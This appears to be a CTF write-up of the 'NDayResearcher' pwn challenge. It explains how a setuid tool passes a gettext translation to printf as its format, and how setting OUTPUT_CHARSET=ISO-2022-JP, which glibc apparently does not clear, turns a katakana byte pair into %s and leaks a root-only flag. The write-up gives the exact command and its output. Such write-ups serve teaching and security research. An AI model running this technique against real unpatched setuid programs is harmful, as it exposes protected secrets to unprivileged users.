---
title: "Translated format string | BSides Algiers 2k26 NDayResearcher writeup"
summary: "A setuid tool uses a translated string as a printf format. I used OUTPUT_CHARSET, an environment variable glibc forgets to clear, to convert the translation to ISO-2022-JP, turned a katakana character into %s, and read the full flag."
comment: "Using translated text as a printf format is way too scary. I laughed a little when I learned that a charset conversion can turn katakana into %s."
---

A writeup of "NDayResearcher", a pwn challenge from BSides Algiers 2k26 CTF. A character encoding conversion creates a `%s` inside a translated string.

> The patch is out. The advisory is public. The PoC isn't.
> Are you ready for your first n-day bug?

- Connection: Press "Start Instance" on the CTF page to get `ncat --ssl-verify <host> 443` (one server per team, expires after 30 minutes)
- Files: `labtoken` (x86-64 ELF), `labtoken.c`
- Tags: format-string, setuid, pwn, glibc, n-day
- Flag: `shellmates{0utput_ch4rs3t_turn5_k4t4k4n4_1nt0_f0rm4t_str1ng5}`

## First look

Connecting drops you into a shell as the normal user `researcher`.

```
  n-day research lab  //  box: lab-07
  A glibc advisory landed this morning (~/ADVISORY.txt).
  No public PoC yet. Prove this box is exploitable: read /root/flag.txt.
```

`labtoken` is setuid root. It shows `/root/flag.txt`, but "only the first 8 characters".

```c
#define _(s) gettext(s)
...
setlocale(LC_ALL, "");
bindtextdomain("labtoken", "/usr/share/locale");
textdomain("labtoken");
...
// only ever show the first 8 characters
printf(_("Lab token: %.8s******** (redacted)\n"), token);
```

```
$ ls -la /usr/local/bin/labtoken
-rwsr-xr-x 1 root root 16728 Dec 16 21:39 /usr/local/bin/labtoken
$ labtoken status
Lab token: shellmat******** (redacted)
```

## The hole

Two things combine.

1. **On the program side**: it uses the translated string (the return value of `gettext`) directly as the `printf` format. If you can change the translation, you can change the format.
2. **On the glibc side (CVE-2026-136270)**: a copy of the advisory is in `~/ADVISORY.txt`. When a setuid program starts, glibc clears dangerous environment variables, but `OUTPUT_CHARSET` was not on that list. `OUTPUT_CHARSET` decides which character encoding the translation is converted to before it is returned. Affected versions are glibc 2.2 to 2.44.

   The server's glibc is `2.39-0ubuntu8.9` (before the fix).

You cannot rewrite the translation file itself. But **you can change the bytes of the translation through encoding conversion**.

## Attack

### 1. Check the environment

```
$ locale -a
C
C.utf8
POSIX
ja_JP.UTF-8
$ ls /usr/share/locale/*/LC_MESSAGES/labtoken.mo
/usr/share/locale/de/LC_MESSAGES/labtoken.mo
/usr/share/locale/fr/LC_MESSAGES/labtoken.mo
/usr/share/locale/ja/LC_MESSAGES/labtoken.mo
```

There is a Japanese locale and a Japanese translation.

### 2. Confirm that the translation works

```
$ LC_ALL=ja_JP.UTF-8 LANGUAGE=ja labtoken status
トークン: shellmat********（伏せ字）   ← "Token: … (redacted)" in Japanese
```

Translations are not used with the `C` or `C.UTF-8` locale, so `LC_ALL` must be set to a real locale.

### 3. Change the encoding to ISO-2022-JP

In ISO-2022-JP (also called JIS encoding), a full-width character is two 7-bit bytes. The first byte of katakana is `0x25`, which is ASCII **`%`**.

| Character | 2 bytes in ISO-2022-JP | Read as ASCII |
|---|---|---|
| ト (to) | `25 48` | `%H` |
| ー (long vowel) | `21 3C` | `!<` |
| ク (ku) | `25 2F` | `%/` |
| ン (n) | `25 73` | **`%s`** |

When the Japanese "トークン: %.8s…" ("Token: %.8s…") is converted, `printf` sees the format `%H!<%/%s: %.8s...`. `%H` and `%/` are unknown specifiers and are printed as they are. **The `%s` that came from "ン" (n) takes the first argument (the whole token).** It has no length limit like `%.8s`, so everything is printed.

```
$ LC_ALL=ja_JP.UTF-8 LANGUAGE=ja OUTPUT_CHARSET=ISO-2022-JP labtoken status | od -c
0000000 033   $   B   %   H   !   <   %   /   s   h   e   l   l   m   a
0000020   t   e   s   {   0   u   t   p   u   t   _   c   h   4   r   s
0000040   3   t   _   t   u   r   n   5   _   k   4   t   4   k   4   n
0000060   4   _   1   n   t   0   _   f   0   r   m   4   t   _   s   t
0000100   r   1   n   g   5   } 033   (   B   :       (   n   u   l   l
0000120   )   *   *   *   *   *   *   *   * 033   $   B   !   J   I   z
```

- The leading `033 $ B` is the switch to full-width. After it, `%H!<%/` is printed as is, and the full flag sits where `%s` was.
- The following `%.8s` reads the second argument (not passed), so it becomes `(null)`.
- The switch control characters make it hard to read in a terminal, so I used `od -c`.

No write like `%n` is needed. Reading is enough.

## Sending commands to the shell over TLS

The connection uses TLS, so I used a small script wrapped with Python's `ssl`.

```python
import socket, ssl, sys
host = sys.argv[1]
ctx = ssl.create_default_context()
s = ctx.wrap_socket(socket.create_connection((host, 443), timeout=15), server_hostname=host)
# send the commands from stdin and print the output
```

## Takeaways

- Using a translation as a format is a normal pattern (`printf(_("..."), ...)`). It is usually safe because translation files live in a trusted place. Encoding conversion broke that assumption.
- In encodings that represent full-width characters with 7 bits, like ISO-2022-JP, ASCII symbols such as `%` and `\` appear inside full-width characters.
- When I tested locally with the translation "Lab token: ..." (starting with "ra" in katakana), the first character "ra" (`%i`) consumed the argument, and it did not work. Which character turns into what depends on the content of the translation.

## Not verified

The CVE number and affected versions come from the copy of `ADVISORY.txt` on the server and the public advisory. I did not check them against the primary sources (the glibc advisory and the oss-security post).
